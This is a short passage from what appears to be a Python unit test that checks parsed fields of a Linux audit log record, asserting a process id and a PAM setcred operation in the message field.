        self.assertEqual(rec.fields.get('pid'), '3020037')
        self.assertIn('op=PAM:setcred', rec.fields.get('msg', ''))
